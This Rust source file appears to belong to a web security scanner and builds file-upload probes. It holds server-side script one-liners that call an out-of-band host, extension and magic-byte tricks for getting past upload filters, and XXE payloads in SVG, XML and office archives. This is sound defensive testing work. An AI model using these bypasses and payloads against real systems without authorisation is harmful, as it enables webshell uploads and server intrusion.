//! The file contents the Upload Scanner uploads. Everything here is harmless:
//! the "active content" markers only carry a random marker string, and the
//! execution/XXE/SSRF payloads do nothing but make an out-of-band request to
//! the scan's OAST host so a callback can *prove* the server ran or parsed the
//! file. No payload carries a shell, a command or any exploit — OxyTalon finds
//! and demonstrates, it does not weaponise.

/// A server-side language whose one-line probe fetches the OAST host when run.
pub(crate) struct Lang {
    pub id: &'static str,
    /// Filename suffixes to try for this language (the executable extension and
    /// the usual filter bypasses). `{m}` in a name is the random stem.
    pub exts: &'static [&'static str],
    /// A `Content-Type` that often slips past a MIME filter for this language.
    pub content_type: &'static str,
    /// Builds the file body from the per-variant OAST host (`<token>.<host>`).
    pub body: fn(host: &str) -> Vec<u8>,
}

fn php_body(host: &str) -> Vec<u8> {
    format!("<?php @file_get_contents(\"http://{host}/\"); ?>\n").into_bytes()
}
fn jsp_body(host: &str) -> Vec<u8> {
    format!(
        "<% try{{ new java.net.URL(\"http://{host}/\").getContent(); }}catch(Exception e){{}} %>\n"
    )
    .into_bytes()
}
fn asp_body(host: &str) -> Vec<u8> {
    format!(
        "<% On Error Resume Next\nSet o=CreateObject(\"MSXML2.ServerXMLHTTP.6.0\")\no.open \"GET\",\"http://{host}/\",False\no.send %>\n"
    )
    .into_bytes()
}
fn aspx_body(host: &str) -> Vec<u8> {
    format!(
        "<%@ Page Language=\"C#\" %><% try{{ new System.Net.WebClient().DownloadString(\"http://{host}/\"); }}catch{{}} %>\n"
    )
    .into_bytes()
}

/// The languages the scanner probes, strongest-first (PHP is the most common).
pub(crate) const LANGS: [Lang; 4] = [
    Lang {
        id: "php",
        exts: &[
            "php",
            "phtml",
            "php5",
            "php7",
            "pht",
            "phar",
            "php.jpg",
            "jpg.php",
            "pHp",
            "php%00.jpg",
            "php.",
        ],
        content_type: "application/octet-stream",
        body: php_body,
    },
    Lang {
        id: "jsp",
        exts: &["jsp", "jspx", "jsp.jpg"],
        content_type: "application/octet-stream",
        body: jsp_body,
    },
    Lang {
        id: "aspx",
        exts: &["aspx", "aspx.jpg"],
        content_type: "application/octet-stream",
        body: aspx_body,
    },
    Lang {
        id: "asp",
        exts: &["asp", "asp.jpg"],
        content_type: "application/octet-stream",
        body: asp_body,
    },
];

/// A magic-byte prefix + `Content-Type` pair that tries to pass a sniffing or
/// MIME filter while the name still ends in an executable extension.
pub(crate) struct Disguise {
    pub id: &'static str,
    pub content_type: &'static str,
    pub prefix: &'static [u8],
}

pub(crate) const DISGUISES: [Disguise; 3] = [
    Disguise {
        id: "gif",
        content_type: "image/gif",
        prefix: b"GIF89a;\n",
    },
    Disguise {
        id: "png",
        content_type: "image/png",
        prefix: b"\x89PNG\r\n\x1a\n",
    },
    Disguise {
        id: "plain",
        content_type: "text/plain",
        prefix: b"",
    },
];

/// A PHP body with a disguise's magic-byte prefix before the script. PHP emits
/// the prefix verbatim and still runs the `<?php` block after it.
pub(crate) fn disguised_php(prefix: &[u8], host: &str) -> Vec<u8> {
    let mut v = prefix.to_vec();
    v.extend_from_slice(&php_body(host));
    v
}

/// An active-content marker file (no script) used by the served-active
/// technique: if the site serves it back rendered, an attacker could plant a
/// page with script (stored XSS). The marker string lets the scanner find it.
pub(crate) struct Marker {
    pub ext: &'static str,
    pub content_type: &'static str,
}

pub(crate) const MARKERS: [Marker; 4] = [
    Marker {
        ext: "html",
        content_type: "text/html",
    },
    Marker {
        ext: "svg",
        content_type: "image/svg+xml",
    },
    Marker {
        ext: "xhtml",
        content_type: "application/xhtml+xml",
    },
    Marker {
        ext: "jpg.html",
        content_type: "image/jpeg",
    },
];

pub(crate) fn marker_body(ext: &str, marker: &str) -> Vec<u8> {
    match ext {
        "svg" => format!(
            "<svg xmlns=\"http://www.w3.org/2000/svg\" width=\"300\" height=\"20\"><text x=\"0\" y=\"15\">{marker}</text></svg>"
        ),
        _ => format!(
            "<!DOCTYPE html><html><head><title>{marker}</title></head><body><p>{marker}</p></body></html>"
        ),
    }
    .into_bytes()
}

/// An SVG that resolves an external entity to the OAST host when parsed.
pub(crate) fn svg_xxe(host: &str) -> Vec<u8> {
    format!(
        "<?xml version=\"1.0\"?>\n<!DOCTYPE svg [<!ENTITY xxe SYSTEM \"http://{host}/\">]>\n\
         <svg xmlns=\"http://www.w3.org/2000/svg\" width=\"300\" height=\"20\"><text x=\"0\" y=\"15\">&xxe;</text></svg>\n"
    )
    .into_bytes()
}

/// A bare XML document with an external-entity DTD pointing at the OAST host.
pub(crate) fn xml_xxe(host: &str) -> Vec<u8> {
    format!(
        "<?xml version=\"1.0\"?>\n<!DOCTYPE data [<!ENTITY xxe SYSTEM \"http://{host}/\">]>\n<data>&xxe;</data>\n"
    )
    .into_bytes()
}

/// The kind of office document to build for an XXE probe.
pub(crate) enum Office {
    Docx,
    Xlsx,
}

/// A minimal OOXML (DOCX/XLSX) archive whose main part carries an
/// external-entity DTD. It is not a valid office document — it only needs the
/// server's XML parser to resolve the entity when it opens the archive.
pub(crate) fn office_xxe(office: &Office, host: &str) -> Vec<u8> {
    let doctype = format!("<!DOCTYPE r [<!ENTITY xxe SYSTEM \"http://{host}/\">]>");
    let (main_path, main_body, ct) = match office {
        Office::Docx => (
            "word/document.xml",
            format!(
                "<?xml version=\"1.0\"?>\n{doctype}\n<w:document xmlns:w=\"http://schemas.openxmlformats.org/wordprocessingml/2006/main\"><w:body><w:p><w:r><w:t>&xxe;</w:t></w:r></w:p></w:body></w:document>"
            ),
            "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml",
        ),
        Office::Xlsx => (
            "xl/workbook.xml",
            format!(
                "<?xml version=\"1.0\"?>\n{doctype}\n<workbook xmlns=\"http://schemas.openxmlformats.org/spreadsheetml/2006/main\"><sheets><sheet name=\"&xxe;\" sheetId=\"1\" r:id=\"rId1\"/></sheets></workbook>"
            ),
            "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml",
        ),
    };
    let content_types = format!(
        "<?xml version=\"1.0\"?>\n<Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\"><Default Extension=\"rels\" ContentType=\"application/vnd.openxmlformats-package.relationships+xml\"/><Default Extension=\"xml\" ContentType=\"application/xml\"/><Override PartName=\"/{main_path}\" ContentType=\"{ct}\"/></Types>"
    );
    let rels = format!(
        "<?xml version=\"1.0\"?>\n<Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\"><Relationship Id=\"rId1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument\" Target=\"/{main_path}\"/></Relationships>"
    );
    zip_store(&[
        ("[Content_Types].xml", content_types.as_bytes()),
        ("_rels/.rels", rels.as_bytes()),
        (main_path, main_body.as_bytes()),
    ])
}

/// A ZIP archive with every entry stored (no compression). Enough for an office
/// XXE probe without pulling in a compressor.
fn zip_store(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut out = Vec::new();
    let mut central = Vec::new();
    let mut offsets: Vec<u32> = Vec::new();
    for (name, data) in entries {
        offsets.push(out.len() as u32);
        let crc = crc32(data);
        let n = name.as_bytes();
        // Local file header.
        out.extend_from_slice(&[0x50, 0x4b, 0x03, 0x04]);
        out.extend_from_slice(&20u16.to_le_bytes()); // version needed
        out.extend_from_slice(&0u16.to_le_bytes()); // flags
        out.extend_from_slice(&0u16.to_le_bytes()); // method: stored
        out.extend_from_slice(&0u16.to_le_bytes()); // mod time
        out.extend_from_slice(&0u16.to_le_bytes()); // mod date
        out.extend_from_slice(&crc.to_le_bytes());
        out.extend_from_slice(&(data.len() as u32).to_le_bytes());
        out.extend_from_slice(&(data.len() as u32).to_le_bytes());
        out.extend_from_slice(&(n.len() as u16).to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes()); // extra len
        out.extend_from_slice(n);
        out.extend_from_slice(data);
    }
    for ((name, data), &off) in entries.iter().zip(&offsets) {
        let crc = crc32(data);
        let n = name.as_bytes();
        central.extend_from_slice(&[0x50, 0x4b, 0x01, 0x02]);
        central.extend_from_slice(&20u16.to_le_bytes()); // version made by
        central.extend_from_slice(&20u16.to_le_bytes()); // version needed
        central.extend_from_slice(&0u16.to_le_bytes()); // flags
        central.extend_from_slice(&0u16.to_le_bytes()); // method
        central.extend_from_slice(&0u16.to_le_bytes()); // time
        central.extend_from_slice(&0u16.to_le_bytes()); // date
        central.extend_from_slice(&crc.to_le_bytes());
        central.extend_from_slice(&(data.len() as u32).to_le_bytes());
        central.extend_from_slice(&(data.len() as u32).to_le_bytes());
        central.extend_from_slice(&(n.len() as u16).to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes()); // extra
        central.extend_from_slice(&0u16.to_le_bytes()); // comment
        central.extend_from_slice(&0u16.to_le_bytes()); // disk
        central.extend_from_slice(&0u16.to_le_bytes()); // internal attrs
        central.extend_from_slice(&0u32.to_le_bytes()); // external attrs
        central.extend_from_slice(&off.to_le_bytes());
        central.extend_from_slice(n);
    }
    let central_off = out.len() as u32;
    let central_len = central.len() as u32;
    out.extend_from_slice(&central);
    // End of central directory.
    out.extend_from_slice(&[0x50, 0x4b, 0x05, 0x06]);
    out.extend_from_slice(&0u16.to_le_bytes()); // disk
    out.extend_from_slice(&0u16.to_le_bytes()); // disk with central
    out.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    out.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    out.extend_from_slice(&central_len.to_le_bytes());
    out.extend_from_slice(&central_off.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes()); // comment len
    out
}

/// CRC-32 (IEEE, the ZIP polynomial), table-less.
fn crc32(data: &[u8]) -> u32 {
    let mut crc: u32 = 0xFFFF_FFFF;
    for &b in data {
        crc ^= b as u32;
        for _ in 0..8 {
            let mask = (crc & 1).wrapping_neg();
            crc = (crc >> 1) ^ (0xEDB8_8320 & mask);
        }
    }
    !crc
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn crc32_matches_known_vector() {
        // CRC-32 of "123456789" is 0xCBF43926.
        assert_eq!(crc32(b"123456789"), 0xCBF4_3926);
    }

    #[test]
    fn office_archive_has_a_zip_signature_and_the_entity() {
        let docx = office_xxe(&Office::Docx, "abc.oast.example");
        assert_eq!(&docx[..4], b"PK\x03\x04");
        // End-of-central-directory signature present.
        assert!(docx.windows(4).any(|w| w == b"PK\x05\x06"));
        let text = String::from_utf8_lossy(&docx);
        assert!(text.contains("abc.oast.example"));
        assert!(text.contains("<!ENTITY xxe SYSTEM"));
    }

    #[test]
    fn disguised_php_keeps_the_prefix_then_the_script() {
        let b = disguised_php(b"GIF89a;", "t.h");
        assert!(b.starts_with(b"GIF89a;"));
        assert!(String::from_utf8_lossy(&b).contains("<?php"));
        assert!(String::from_utf8_lossy(&b).contains("http://t.h/"));
    }
}
